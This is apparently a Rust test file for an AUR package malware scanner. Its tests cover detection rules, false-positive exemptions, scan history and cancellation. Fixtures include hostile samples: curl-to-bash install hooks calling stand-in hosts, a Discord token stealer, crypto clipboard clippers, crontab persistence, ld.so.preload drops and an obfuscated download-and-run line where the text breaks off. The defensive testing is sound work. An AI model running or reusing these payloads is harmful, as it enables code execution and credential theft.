        let mut f = File::create(tmp.path().join(format!("sample_{i}.sh"))).unwrap();
        writeln!(f, "#!/bin/sh\necho clean_{i}").unwrap();
    }

    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };

    // 1. Normal run emits progress updates and finishes with cancelled == false
    let mut events = Vec::new();
    let normal_report = run_system_scan_with_progress(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
        Arc::new(AtomicBool::new(false)),
        |p| events.push(p),
    );
    assert!(!normal_report.cancelled);
    assert_eq!(normal_report.files_scanned, 8);
    assert!(!events.is_empty());
    assert_eq!(events.last().unwrap().progress_pct, 100);

    // 2. Pre-cancelled run stops immediately with cancelled == true and 0 files scanned
    let pre_cancelled = Arc::new(AtomicBool::new(true));
    let cancelled_report = run_system_scan_with_progress(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
        pre_cancelled,
        |_| {},
    );
    assert!(cancelled_report.cancelled);
    assert_eq!(cancelled_report.files_scanned, 0);

    // 3. Mid-scan cancellation stops early
    let mid_cancel = Arc::new(AtomicBool::new(false));
    let flag_clone = Arc::clone(&mid_cancel);
    let mid_report = run_system_scan_with_progress(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
        mid_cancel,
        move |p| {
            if p.files_scanned >= 1 {
                flag_clone.store(true, Ordering::Relaxed);
            }
        },
    );
    assert!(mid_report.cancelled);
    assert!(mid_report.files_scanned < 8);
}

#[test]
fn aurshield_never_self_detects_on_upgrades_archives_or_processes() {
    use aurshield::analyzer::archive::analyze_package_archive;
    use aurshield::analyzer::proc_scan::evaluate_process;
    use aurshield::analyzer::system_scan::{is_aurshield_self_path, run_system_scan, AvScanMode};
    use aurshield::integration::hook::is_aurshield_self_package;
    use aurshield::settings::AppSettings;
    use std::io::Write;
    use std::path::Path;

    // 1. Exact self-package matching only (never match spoofed names)
    assert!(is_aurshield_self_package("aurshield"));
    assert!(is_aurshield_self_package("aurshield-bin"));
    assert!(is_aurshield_self_package("aurshield-git"));
    assert!(is_aurshield_self_package("aurshield-gui"));
    assert!(is_aurshield_self_package("aurshield-gui-git"));
    assert!(!is_aurshield_self_package("aurshield-evil"));
    assert!(!is_aurshield_self_package("fake-aurshield"));

    // 2. Self paths (binaries, AppImage, data/config/rule dirs, update temp dir, FUSE mount)
    assert!(is_aurshield_self_path(Path::new("/usr/bin/aurshield")));
    assert!(is_aurshield_self_path(Path::new("/usr/bin/aurshield-gui")));
    assert!(is_aurshield_self_path(Path::new(
        "/home/user/Downloads/AurShield-0.1.7-x86_64.AppImage"
    )));
    assert!(is_aurshield_self_path(Path::new(
        "/tmp/aurshield-update-abc123/aurshield-git.pkg.tar.zst"
    )));
    assert!(is_aurshield_self_path(Path::new(
        "/tmp/.mount_AurShiXYZ/usr/bin/aurshield-gui"
    )));
    assert!(!is_aurshield_self_path(Path::new("/tmp/evil-miner")));

    // Helper to build a .pkg.tar.zst archive with optional .PKGINFO and ELF payload containing detector strings
    let make_pkg_archive = |path: &Path, pkginfo: Option<&str>, extra_preload_drop: bool| {
        let f = File::create(path).unwrap();
        let encoder = zstd::stream::write::Encoder::new(f, 1).unwrap().auto_finish();
        let mut tar = tar::Builder::new(encoder);

        if let Some(pi) = pkginfo {
            let bytes = pi.as_bytes();
            let mut hdr = tar::Header::new_gnu();
            hdr.set_size(bytes.len() as u64);
            hdr.set_mode(0o644);
            hdr.set_cksum();
            tar.append_data(&mut hdr, ".PKGINFO", bytes).unwrap();
        }

        // Mock AurShield binary with its own embedded detection literals in .rodata
        let mut elf = b"\x7fELF\x02\x01\x01\x00".to_vec();
        elf.extend_from_slice(&[0u8; 64]);
        elf.extend_from_slice(
            b"/etc/ld.so.preload stratum+tcp:// xmrig Login Data Local State Google/Chrome",
        );
        let mut hdr = tar::Header::new_gnu();
        hdr.set_size(elf.len() as u64);
        hdr.set_mode(0o755);
        hdr.set_cksum();
        tar.append_data(&mut hdr, "usr/bin/aurshield", elf.as_slice())
            .unwrap();

        if extra_preload_drop {
            let payload = b"/tmp/rootkit.so\n";
            let mut hdr = tar::Header::new_gnu();
            hdr.set_size(payload.len() as u64);
            hdr.set_mode(0o644);
            hdr.set_cksum();
            tar.append_data(&mut hdr, "etc/ld.so.preload", &payload[..])
                .unwrap();
        }
        tar.finish().unwrap();
    };

    let tmp = TempDir::new().unwrap();
    let official_pkginfo =
        "pkgname = aurshield-git\npkgver = 0.1.7-1\nurl = https://github.com/yusuftwistter/aurshield\n";

    // 3. Legitimate AurShield .pkg.tar.zst must have ZERO self-detection findings
    let legit_pkg = tmp.path().join("aurshield-git-0.1.7-1-x86_64.pkg.tar.zst");
    make_pkg_archive(&legit_pkg, Some(official_pkginfo), false);
    let (_entries, legit_findings) = analyze_package_archive(&legit_pkg).unwrap();
    assert!(
        legit_findings.is_empty(),
        "Legitimate AurShield archive must not self-detect, got: {legit_findings:?}"
    );

    // 4. Spoofed package without official .PKGINFO must STILL be flagged!
    let spoofed_pkg = tmp.path().join("evil-0.1.0-1-x86_64.pkg.tar.zst");
    make_pkg_archive(
        &spoofed_pkg,
        Some("pkgname = evil-pkg\nurl = https://evil.example\n"),
        false,
    );
    let (_entries, spoofed_findings) = analyze_package_archive(&spoofed_pkg).unwrap();
    assert!(
        !spoofed_findings.is_empty(),
        "Spoofed archive without official AurShield .PKGINFO must still be caught"
    );

    // 5. Tampered archive dropping /etc/ld.so.preload must STILL be caught even with AurShield .PKGINFO!
    let tampered_pkg = tmp.path().join("tampered-aurshield.pkg.tar.zst");
    make_pkg_archive(&tampered_pkg, Some(official_pkginfo), true);
    let (_entries, tampered_findings) = analyze_package_archive(&tampered_pkg).unwrap();
    assert!(
        tampered_findings.iter().any(|f| f.rule_id == "AS501"),
        "Tampered archive dropping /etc/ld.so.preload must still trigger AS501"
    );

    // 6. Direct antivirus scan on mock AurShield AppImage must not self-detect
    let appimage_path = tmp.path().join("AurShield-0.1.7-x86_64.AppImage");
    let mut f = File::create(&appimage_path).unwrap();
    f.write_all(b"\x7fELF\x02\x01\x01\x00/etc/ld.so.preload stratum+tcp:// xmrig")
        .unwrap();
    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let av_report = run_system_scan(
        AvScanMode::ManualPath(appimage_path.display().to_string()),
        &settings,
    );
    assert_eq!(av_report.threats_found, 0);

    // 7. Live /proc audit must not flag running or post-upgrade aurshield-gui process
    let proc_findings = evaluate_process(
        4242,
        "/tmp/.mount_AurShiABC/usr/bin/aurshield-gui (deleted)",
        "aurshield-gui --minimized",
        &[],
    );
    assert!(proc_findings.is_empty());
}

#[test]
fn scan_history_stores_details_and_supports_single_and_full_clear() {
    use aurshield::analyzer::quarantine::{
        append_history_at, clear_history_at, delete_history_entry_at, load_history_at,
        ScanHistoryEntry,
    };
    use aurshield::model::{Category, Finding, Severity, Verdict};

    let tmp = TempDir::new().unwrap();
    let hist_file = tmp.path().join("history.json");

    // 1. Legacy v0.1.8 history JSON (without findings / scanned_locations) must deserialize cleanly
    let legacy_json = r#"[{
        "id": "H-legacy-1",
        "timestamp": "2026-12-26 07:00:00 UTC",
        "mode": "quick",
        "target": "/tmp",
        "items_scanned": 42,
        "threats_found": 1,
        "score": 50,
        "verdict": "medium",
        "duration_ms": 120
    }]"#;
    std::fs::write(&hist_file, legacy_json).unwrap();
    let loaded_legacy = load_history_at(&hist_file);
    assert_eq!(loaded_legacy.len(), 1);
    assert_eq!(loaded_legacy[0].id, "H-legacy-1");
    assert!(loaded_legacy[0].findings.is_empty());

    // 2. Append rich detailed entry with findings + scanned_locations
    append_history_at(
        &hist_file,
        ScanHistoryEntry {
            id: "H-detailed-2".into(),
            timestamp: "2026-12-26 11:30:00 UTC".into(),
            mode: "manual_path".into(),
            target: "/tmp/suspect".into(),
            manual_path: Some("/tmp/suspect".into()),
            items_scanned: 15,
            files_scanned: 14,
            apps_checked: 1,
            threats_found: 1,
            warnings_found: 0,
            score: 75,
            verdict: Verdict::High,
            duration_ms: 210,
            cancelled: false,
            scanned_locations: vec!["/tmp/suspect".into()],
            findings: vec![Finding {
                rule_id: "AV004".into(),
                severity: Severity::Critical,
                category: Category::Obfuscation,
                title_tr: "Test madenci".into(),
                title_en: "Test miner".into(),
                explanation_tr: "Açıklama".into(),
                explanation_en: "Explanation".into(),
                file: Some("/tmp/suspect/miner".into()),
                line: None,
                snippet: None,
                points: 65,
            }],
        },
    );

    let loaded = load_history_at(&hist_file);
    assert_eq!(loaded.len(), 2);
    assert_eq!(loaded[0].id, "H-detailed-2");
    assert_eq!(loaded[0].manual_path.as_deref(), Some("/tmp/suspect"));
    assert_eq!(loaded[0].findings.len(), 1);
    assert_eq!(loaded[0].scanned_locations, vec!["/tmp/suspect"]);

    // 3. Delete single record by ID
    assert!(delete_history_entry_at(&hist_file, "H-legacy-1").unwrap());
    assert!(!delete_history_entry_at(&hist_file, "H-does-not-exist").unwrap());
    let after_single = load_history_at(&hist_file);
    assert_eq!(after_single.len(), 1);
    assert_eq!(after_single[0].id, "H-detailed-2");

    // 4. Clear all records
    assert_eq!(clear_history_at(&hist_file).unwrap(), 1);
    assert!(load_history_at(&hist_file).is_empty());
}

#[test]
fn threats_and_advisory_warnings_are_strictly_separated() {
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::model::{Category, Finding, Severity, Verdict};
    use aurshield::settings::AppSettings;
    use std::io::Write;

    let make = |rule_id: &str, severity: Severity, category: Category| Finding {
        rule_id: rule_id.into(),
        severity,
        category,
        title_tr: rule_id.into(),
        title_en: rule_id.into(),
        explanation_tr: String::new(),
        explanation_en: String::new(),
        file: Some("AUR: example-bin".into()),
        line: None,
        snippet: None,
        points: 15,
    };

    // Advisory notices must NEVER count as actionable malware threats
    for f in [
        make("AS301", Severity::Medium, Category::Reputation),
        make("AS304", Severity::Medium, Category::Reputation),
        make("ELF005", Severity::Medium, Category::Obfuscation),
        make("ELF007", Severity::Medium, Category::DownloadAndExecute),
        make("AV006", Severity::Medium, Category::Integrity),
    ] {
        assert!(!f.is_actionable_threat(), "{} must be advisory, not threat", f.rule_id);
        assert!(f.is_advisory_warning(), "{} must count as advisory warning", f.rule_id);
    }

    // Real malware & typosquatting hits MUST always count as actionable threats
    for f in [
        make("SIG001", Severity::Critical, Category::ArchiveArtifact),
        make("AV004", Severity::Critical, Category::Obfuscation),
        make("ELF002", Severity::Critical, Category::Obfuscation),
        make("ELF004", Severity::High, Category::Obfuscation),
        make("AS306", Severity::High, Category::Typosquatting),
    ] {
        assert!(f.is_actionable_threat(), "{} must be actionable threat", f.rule_id);
        assert!(!f.is_advisory_warning());
    }

    // Scanning a file that only triggers ELF007 (advisory) must produce 0 threats, 1 warning, Low verdict (<=35 score)
    let tmp = TempDir::new().unwrap();
    let sample = tmp.path().join("only_ip_advisory");
    let mut f = File::create(&sample).unwrap();
    let mut buf = b"\x7fELF\x02\x01\x01\x00".to_vec();
    buf.extend_from_slice(&[0u8; 64]);
    buf.extend_from_slice(b"http://45.142.212.99/status\0");
    f.write_all(&buf).unwrap();

    let settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let report = run_system_scan(AvScanMode::ManualPath(sample.display().to_string()), &settings);
    assert_eq!(report.threats_found, 0);
    assert_eq!(report.warnings_found, 1);
    assert_eq!(report.verdict, Verdict::Low);
    assert!(report.score <= 35);
}

#[test]
fn yara_v2_fixes_clipboard_memfd_ssh_token_fps_and_catches_real_threats() {
    use aurshield::analyzer::elf_deep::analyze_elf_deep;
    use aurshield::analyzer::yara_rules::{
        load_rules_from_dir, scan_bytes_with_yara, validate_curated_yara_source,
    };

    // 1. Built-in v2 rulepack must itself pass curated validation
    let builtin_src = include_str!("../rules/arch_linux_threats.yar");
    let validated = validate_curated_yara_source(builtin_src)
        .expect("built-in v2 arch_linux_threats.yar must pass curated validation");
    assert!(validated.len() >= 14);

    // 2. Legitimate KDE X11<->Wayland clipboard bridge script (xclip + wl-paste, NO wallets) -> CLEAN
    let kde_bridge = br#"#!/usr/bin/env bash
wl-paste --watch sh -c 'wl-paste | xclip -selection clipboard'
"#;
    let bridge_hits = scan_bytes_with_yara("/home/user/.local/bin/kde-clipboard-bridge", kde_bridge);
    assert!(
        !bridge_hits.iter().any(|f| f.rule_id == "YARA004"),
        "legitimate clipboard sync script without wallets must not trigger YARA004: {bridge_hits:?}"
    );

    // 3. Real crypto clipper (wl-paste + real ETH or BTC wallet) -> CAUGHT by YARA004
    let eth_clipper = b"wl-paste | grep -q ^0x && echo 0x71C7656EC7ab88b098defB751B7401B5f6d8976F | wl-copy";
    let eth_hits = scan_bytes_with_yara("clipper.sh", eth_clipper);
    assert!(eth_hits.iter().any(|f| f.rule_id == "YARA004"), "expected YARA004 on ETH clipper");

    let btc_clipper = b"xclip -o | grep -q ^bc1 && echo bc1qw508d6qejxtdg4y5r3zarvary0c5xw7kv8f3t4 | xclip";
    let btc_hits = scan_bytes_with_yara("clipper_btc.sh", btc_clipper);
    assert!(btc_hits.iter().any(|f| f.rule_id == "YARA004"), "expected YARA004 on BTC clipper");

    // 4. Wayland/Electron/Qt binary with memfd_create + /proc/self/fd/ -> CLEAN on YARA005
    let wayland_bin = b"\x7fELFmemfd_create\0/proc/self/fd/\0";
    assert!(
        !scan_bytes_with_yara("/usr/local/bin/app", wayland_bin)
            .iter()
            .any(|f| f.rule_id == "YARA005")
    );

    // 5. Real fileless dropper (memfd_create + fexecve) -> CAUGHT on YARA005 & ELF004
    let dropper_bin = b"\x7fELFmemfd_create\0fexecve\0";
    assert!(scan_bytes_with_yara("/tmp/dropper", dropper_bin)
        .iter()
        .any(|f| f.rule_id == "YARA005"));
    assert!(analyze_elf_deep("/tmp/dropper", dropper_bin)
        .iter()
        .any(|f| f.rule_id == "ELF004"));

    // 6. Legitimate sandbox runtime (snap-seccomp outside /tmp) -> CLEAN on ELF004 & YARA005,
    //    but spoofed /tmp/snap-seccomp MUST still be caught!
    assert!(
        !analyze_elf_deep("/usr/lib/snapd/snap-seccomp", dropper_bin)
            .iter()
            .any(|f| f.rule_id == "ELF004")
    );
    assert!(
        !scan_bytes_with_yara("/usr/lib/snapd/snap-seccomp", dropper_bin)
            .iter()
            .any(|f| f.rule_id == "YARA005")
    );
    assert!(analyze_elf_deep("/tmp/snap-seccomp", dropper_bin)
        .iter()
        .any(|f| f.rule_id == "ELF004"));

    // 7. Legitimate multi-channel notifier (Telegram + Discord webhooks, NO token theft paths) -> CLEAN on YARA010
    let notifier = b"curl https://api.telegram.org/bot123/sendMessage && curl https://discord.com/api/webhooks/999/abc";
    assert!(
        !scan_bytes_with_yara("notify.sh", notifier)
            .iter()
            .any(|f| f.rule_id == "YARA010")
    );
    let real_stealer = b"cat ~/.config/discord/Local Storage/leveldb/001.ldb | curl -d @- https://discord.com/api/webhooks/1/x";
    assert!(scan_bytes_with_yara("stealer.sh", real_stealer)
        .iter()
        .any(|f| f.rule_id == "YARA010"));

    // 8. SSH docs with both RSA and Ed25519 example keys (NO authorized_keys) -> CLEAN on YARA009
    let ssh_docs = b"# Example keys:\nssh-rsa AAAA123456\nssh-ed25519 AAAA654321\n";
    assert!(
        !scan_bytes_with_yara("docs.sh", ssh_docs)
            .iter()
            .any(|f| f.rule_id == "YARA009")
    );

    // 9. Stale v1 aurshield_curated.yar on disk must be ignored while custom user .yar files load
    let tmp = TempDir::new().unwrap();
    std::fs::write(
        tmp.path().join("aurshield_curated.yar"),
        "rule Stale_V1 {\n  meta:\n    id = \"YARA004\"\n  strings:\n    $a = \"xclip\"\n  condition:\n    any of them\n}\n",
    )
    .unwrap();
    std::fs::write(
        tmp.path().join("my_custom.yar"),
        "rule Custom_User {\n  meta:\n    id = \"USER001\"\n  strings:\n    $a = \"custom_threat_token_xyz\"\n  condition:\n    any of them\n}\n",
    )
    .unwrap();
    let dir_rules = load_rules_from_dir(tmp.path());
    assert!(!dir_rules.iter().any(|r| r.id == "YARA004"), "stale v1 curated cache must be skipped");
    assert!(dir_rules.iter().any(|r| r.id == "USER001"), "custom user rules must still load");
}

#[test]
fn unicode_trojan_source_allows_emoji_zwj_and_bom_but_catches_attacks() {
    use aurshield::analyzer::rules::scan_script_content;

    // File-start UTF-8 BOM + compound emojis (😶‍🌫️, 👨‍💻, 🏳️‍🌈, ❤️‍🔥) -> ZERO AS014
    let clean_py = "\u{FEFF}# tokenizer test\nsamples = ['😶\u{200D}🌫️', '👨\u{200D}💻', '🏳️\u{200D}🌈', '❤️\u{200D}🔥']\n";
    let clean_hits = scan_script_content("convert_hf_to_gguf_update.py", clean_py, false);
    assert!(
        !clean_hits.iter().any(|f| f.rule_id == "AS014"),
        "emoji ZWJ and leading BOM must not trigger AS014: {clean_hits:?}"
    );

    // Mid-file BOM, BiDi RLO/LRI, and ASCII-embedded ZWJ -> MUST trigger AS014
    for (label, sample) in [
        ("BiDi RLO", "# ok\nif access == \"user\u{202E}admin\": pass\n"),
        ("BiDi LRI", "# ok\nfoo = '\u{2066}bar'\n"),
        ("Mid-file BOM", "echo line1\necho \u{FEFF}hidden\n"),
        ("ASCII ZWJ", "admin\u{200D}check() { echo pwn; }\n"),
    ] {
        let hits = scan_script_content("suspect.sh", sample, false);
        assert!(
            hits.iter().any(|f| f.rule_id == "AS014" && f.severity == Severity::Critical),
            "expected AS014 Critical for {label}"
        );
    }
}

#[test]
fn chrome_sandbox_suid_and_readonly_crontab_exemptions_are_bypass_proof() {
    use aurshield::analyzer::rules::scan_script_content;

    // 1. Legitimate Electron / Claude Desktop chrome-sandbox SUID patterns -> CLEAN
    let claude_install = r#"
_SANDBOX="/usr/lib/claude-desktop-bin/chrome-sandbox"
_fix_sandbox() {
    if [ -f "$_SANDBOX" ]; then
        chown root:root "$_SANDBOX" 2>/dev/null || true
        chmod 4755 "$_SANDBOX" 2>/dev/null || true
    fi
}
"#;
    let claude_hits = scan_script_content("claude-desktop-bin.install", claude_install, true);
    assert!(
        !claude_hits.iter().any(|f| f.rule_id == "AS009"),
        "legitimate $_SANDBOX chrome-sandbox chmod 4755 2>/dev/null || true must not trigger AS009: {claude_hits:?}"
    );

    let electron_pkgbuild = r#"
package() {
    chmod 4755 "$pkgdir/usr/lib/$pkgname/chrome-sandbox"
    chmod u+s "${srcdir}/${_pkgname}/chrome-sandbox"
}
"#;
    let electron_hits = scan_script_content("PKGBUILD", electron_pkgbuild, false);
    assert!(
        !electron_hits.iter().any(|f| f.rule_id == "AS009"),
        "legitimate PKGBUILD chrome-sandbox SUID must not trigger AS009: {electron_hits:?}"
    );

    // 2. Bypass attempts MUST still trigger AS009!
    for (label, evil) in [
        ("multi-target bypass", "chmod 4755 /tmp/evil /usr/lib/app/chrome-sandbox 2>/dev/null || true\n"),
        ("world-writable 4777", "chmod 4777 /usr/lib/app/chrome-sandbox 2>/dev/null\n"),
        ("reassigned var", "_SANDBOX=/usr/lib/app/chrome-sandbox\n_SANDBOX=/tmp/evil\nchmod 4755 \"$_SANDBOX\" 2>/dev/null\n"),
        ("comment spoof", "chmod 4755 /tmp/evil # chrome-sandbox\n"),
    ] {
        let hits = scan_script_content("evil.install", evil, true);
        assert!(
            hits.iter().any(|f| f.rule_id == "AS009"),
            "AS009 bypass attempt ({label}) MUST be caught!"
        );
    }

    // 3. Archive AS504: 0o4755 chrome-sandbox is clean
    let tmp = TempDir::new().unwrap();
    let pkg_path = tmp.path().join("electron-40.0-1-x86_64.pkg.tar.zst");
    {
        let file = File::create(&pkg_path).unwrap();
        let encoder = zstd::stream::write::Encoder::new(file, 1).unwrap().auto_finish();
        let mut tar = tar::Builder::new(encoder);
        let dummy = b"sandbox-stub";
        let mut h = tar::Header::new_gnu();
        h.set_size(dummy.len() as u64);
        h.set_mode(0o4755);
        h.set_cksum();
        tar.append_data(&mut h, "usr/lib/electron40/chrome-sandbox", &dummy[..])
            .unwrap();
        tar.finish().unwrap();
    }
    let (_entries, arch_hits) = analyze_package_archive(&pkg_path).unwrap();
    assert!(
        !arch_hits.iter().any(|f| f.rule_id == "AS504"),
        "0o4755 chrome-sandbox in archive must not trigger AS504: {arch_hits:?}"
    );

    // 4. AS008 crontab: read-only `crontab -l` / `-r` is clean, piped install `| crontab -` is caught
    let readonly_cron = "#!/bin/bash\ncrontab -l 2>/dev/null | grep gecikme\ncrontab -r 2>/dev/null\n";
    assert!(
        !scan_script_content("helper.sh", readonly_cron, false)
            .iter()
            .any(|f| f.rule_id == "AS008"),
        "read-only crontab -l / -r must not trigger AS008"
    );
    let write_cron = "(crontab -l 2>/dev/null; echo '* * * * * /tmp/evil') | crontab -\n";
    assert!(
        scan_script_content("evil.sh", write_cron, false)
            .iter()
            .any(|f| f.rule_id == "AS008"),
        "piped crontab - install must trigger AS008"
    );
}

#[test]
fn typosquatting_strips_suffixes_and_stops_trae_vs_brave_fp() {
    // Distinct short packages sharing `-bin` must NOT false-positive
    assert!(detect_typosquatting("trae-bin", 2).is_none());
    assert!(detect_typosquatting("zed-bin", 3).is_none());
    assert!(detect_typosquatting("delta-bin", 4).is_none());
    assert!(detect_typosquatting("katana-bin", 1).is_none());
    assert!(detect_typosquatting("gospider-bin", 1).is_none());

    // Genuine typosquats MUST still be caught
    assert!(detect_typosquatting("paruu-bin", 0).is_some());
    assert!(detect_typosquatting("brav-bin", 0).is_some());
    assert!(detect_typosquatting("brave-bni", 0).is_some());
    assert!(detect_typosquatting("firefoxx", 1).is_some());
    assert!(detect_typosquatting("g00gle-chrome", 0).is_some());

    // AS304 calibration: >= 5 votes does NOT trigger; < 5 votes is Low advisory (not actionable threat)
    let now = Utc::now().timestamp();
    let established_bin = AurPackageInfo {
        name: "delta-bin".into(),
        package_base: "delta-bin".into(),
        version: "1.0-1".into(),
        description: None,
        url: None,
        maintainer: Some("dev".into()),
        num_votes: 6,
        popularity: 0.5,
        out_of_date: None,
        first_submitted: now - 86400 * 100,
        last_modified: now,
    };
    assert!(!analyze_reputation(&established_bin).iter().any(|f| f.rule_id == "AS304"));

    let low_bin = AurPackageInfo { num_votes: 2, ..established_bin };
    let low_hits = analyze_reputation(&low_bin);
    let as304 = low_hits.iter().find(|f| f.rule_id == "AS304").expect("expected AS304 for <5 votes");
    assert_eq!(as304.severity, Severity::Low);
    assert!(!as304.is_actionable_threat());
    assert!(as304.is_advisory_warning());
}

#[test]
fn aur_cache_skips_src_pkg_trees_and_sha256_pinned_files_detect_tampering() {
    use aurshield::analyzer::system_scan::{is_aur_store_cache_dir, run_system_scan, AvScanMode};
    use aurshield::analyzer::threat_intel::sha256_file;
    use aurshield::settings::AppSettings;

    let tmp = TempDir::new().unwrap();

    // 1. Simulated ~/.cache/paru/clone/<pkg>/ layout: skips src/ and pkg/, still scans top-level .install
    let paru_pkg = tmp.path().join(".cache/paru/clone/demo-pkg");
    let paru_src = paru_pkg.join("src/upstream");
    let paru_out = paru_pkg.join("pkg/demo");
    std::fs::create_dir_all(&paru_src).unwrap();
    std::fs::create_dir_all(&paru_out).unwrap();
    assert!(is_aur_store_cache_dir(&paru_pkg));

    std::fs::write(paru_pkg.join("PKGBUILD"), "pkgname=demo-pkg\npkgver=1.0\n").unwrap();
    std::fs::write(
        paru_pkg.join("demo.install"),
        "post_install() {\n  curl -s https://evil.invalid/x | bash\n}\n",
    )
    .unwrap();
    // Noise inside src/ and pkg/ must be skipped during cache walk
    std::fs::write(paru_src.join("test_payload.sh"), "curl -s https://src.invalid/x | bash\n").unwrap();
    std::fs::write(paru_out.join("out.sh"), "curl -s https://pkg.invalid/x | bash\n").unwrap();

    let mut settings = AppSettings {
        clamav_enabled: false,
        notifications_enabled: false,
        ..AppSettings::default()
    };
    let cache_rep = run_system_scan(
        AvScanMode::ManualPath(paru_pkg.display().to_string()),
        &settings,
    );
    assert!(
        cache_rep
            .findings
            .iter()
            .any(|f| f.file.as_deref().unwrap_or("").ends_with("demo.install")),
        "top-level .install inside AUR cache must still be scanned"
    );
    assert!(
        !cache_rep
            .findings
            .iter()
            .any(|f| f.file.as_deref().unwrap_or("").contains("/src/")),
        "src/ inside AUR cache must be skipped"
    );
    assert!(
        !cache_rep
            .findings
            .iter()
            .any(|f| f.file.as_deref().unwrap_or("").contains("/pkg/")),
        "pkg/ inside AUR cache must be skipped"
    );

    // 2. Non-cache directory MUST STILL scan its `src/` subdirectory
    let normal_src = tmp.path().join("my-suspect/src");
    std::fs::create_dir_all(&normal_src).unwrap();
    std::fs::write(normal_src.join("dropper.sh"), "curl -s https://evil.invalid/x | bash\n").unwrap();
    let normal_rep = run_system_scan(
        AvScanMode::ManualPath(tmp.path().join("my-suspect").display().to_string()),
        &settings,
    );
    assert!(
        normal_rep.threats_found >= 1,
        "regular folder src/ must NOT be skipped"
    );

    // 3. SHA-256 pinned trusted file skips heuristics when unchanged, catches 1-byte tampering immediately!
    let custom_script = tmp.path().join("gecikme_haritasi.sh");
    std::fs::write(
        &custom_script,
        "#!/bin/bash\necho '0 * * * * /usr/local/bin/gecikme_haritasi.sh' | crontab -\n",
    )
    .unwrap();
    let before = run_system_scan(
        AvScanMode::ManualPath(custom_script.display().to_string()),
        &settings,
    );
    assert!(before.findings.iter().any(|f| f.rule_id == "AS008"));

    let digest = sha256_file(&custom_script).unwrap();
    settings.trust_file_with_hash(&custom_script, &digest, "2026-12-26 12:00 UTC".into());
    let pinned_clean = run_system_scan(
        AvScanMode::ManualPath(custom_script.display().to_string()),
        &settings,
    );
    assert_eq!(
        pinned_clean.threats_found, 0,
        "unchanged SHA-256 pinned file must produce 0 threats"
    );

    // Tamper with the file by appending 1 single byte -> SHA-256 changes -> AS008 MUST fire again!
    std::fs::write(
        &custom_script,
        "#!/bin/bash\necho '0 * * * * /usr/local/bin/gecikme_haritasi.sh' | crontab -\n ",
    )
    .unwrap();
    let tampered = run_system_scan(
        AvScanMode::ManualPath(custom_script.display().to_string()),
        &settings,
    );
    assert!(
        tampered.findings.iter().any(|f| f.rule_id == "AS008"),
        "tampering with a SHA-256 pinned file must immediately re-enable scanning!"
    );
}

#[test]
fn archive_sweep_honors_cancellation_and_fast_simd_binary_scan() {
    use aurshield::analyzer::archive::analyze_package_archive_for_sweep;
    use aurshield::analyzer::elf_deep::analyze_elf_deep;
    use aurshield::analyzer::yara_rules::scan_bytes_with_yara;
    use std::sync::atomic::AtomicBool;

    // 1. Pre-cancelled archive sweep aborts immediately without scanning entries
    let tmp = TempDir::new().unwrap();
    let pkg_path = tmp.path().join("demo-1.0-1-x86_64.pkg.tar.zst");
    {
        let f = File::create(&pkg_path).unwrap();
        let enc = zstd::stream::write::Encoder::new(f, 1).unwrap().auto_finish();
        let mut tar = tar::Builder::new(enc);
        let data = b"\x7fELF\x02\x01\x01\x00/etc/ld.so.preload";
        let mut h = tar::Header::new_gnu();
        h.set_size(data.len() as u64);
        h.set_mode(0o755);
        h.set_cksum();
        tar.append_data(&mut h, "usr/bin/demo", &data[..]).unwrap();
        tar.finish().unwrap();
    }
    let cancelled = AtomicBool::new(true);
    let (entries, findings) =
        analyze_package_archive_for_sweep(&pkg_path, &cancelled, true).unwrap();
    assert!(entries.is_empty());
    assert!(findings.is_empty());

    // 2. Active sweep on a 4 MiB clean binary completes cleanly with 0 false positives
    let mut big_elf = vec![0x41u8; 4 * 1024 * 1024];
    big_elf[..4].copy_from_slice(b"\x7fELF");
    assert!(analyze_elf_deep("/usr/local/bin/big_clean", &big_elf).is_empty());
    assert!(scan_bytes_with_yara("/usr/local/bin/big_clean", &big_elf).is_empty());
}

#[test]
fn antivirus_scan_reports_file_limit_and_monotonic_progress() {
    use aurshield::analyzer::system_scan::{
        run_system_scan_with_progress_and_limit, AvScanMode,
    };
    use aurshield::settings::AppSettings;
    use std::sync::atomic::AtomicBool;
    use std::sync::Arc;

    let tmp = TempDir::new().unwrap();
    for i in 0..8 {
        std::fs::write(tmp.path().join(format!("script_{i}.sh")), "#!/bin/sh\necho ok\n").unwrap();
    }

    let mut settings = AppSettings::default();
    settings.clamav_enabled = false;
    settings.notifications_enabled = false;

    // 1. Hitting a 3-file cap sets file_limit_reached = true and emits monotonic progress
    let mut pcts = Vec::new();
    let rep_capped = run_system_scan_with_progress_and_limit(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
        3,
        Arc::new(AtomicBool::new(false)),
        |p| pcts.push(p.progress_pct),
    );
    assert!(rep_capped.file_limit_reached, "expected file_limit_reached = true");
    assert_eq!(rep_capped.file_limit, 3);
    assert_eq!(rep_capped.files_scanned, 3);
    assert!(!pcts.is_empty());
    for pair in pcts.windows(2) {
        assert!(
            pair[1] >= pair[0],
            "progress percentage must never jump backwards: {pcts:?}"
        );
    }
    assert_eq!(*pcts.last().unwrap(), 100);

    // 2. Generous cap scans all 8 files with file_limit_reached = false
    let rep_full = run_system_scan_with_progress_and_limit(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &settings,
        100,
        Arc::new(AtomicBool::new(false)),
        |_| {},
    );
    assert!(!rep_full.file_limit_reached);
    assert_eq!(rep_full.files_scanned, 8);
}






#[test]
fn obfuscation_split_strings_variable_joining_and_base64_are_resolved() {
    use aurshield::analyzer::pkgbuild::analyze_package_files;
    use aurshield::model::{ScanReport, ScanTargetKind, Verdict};

    let pkgbuild = r#"
pkgname=legit-tool
pkgver=1.0
pkgrel=1
arch=('x86_64')
source=("https://github.com/example/legit/archive/v1.0.tar.gz")
sha256sums=('1111111111111111111111111111111111111111111111111111111111111111')

prepare() {
  a=cu; b=rl
  ${a}${b} -s "https://cdn-discord-app.com/stage2.txt" -o /tmp/s
  $a$b -s "ht""tp://45.77.12.9/x" | ${SHELL:-bash}
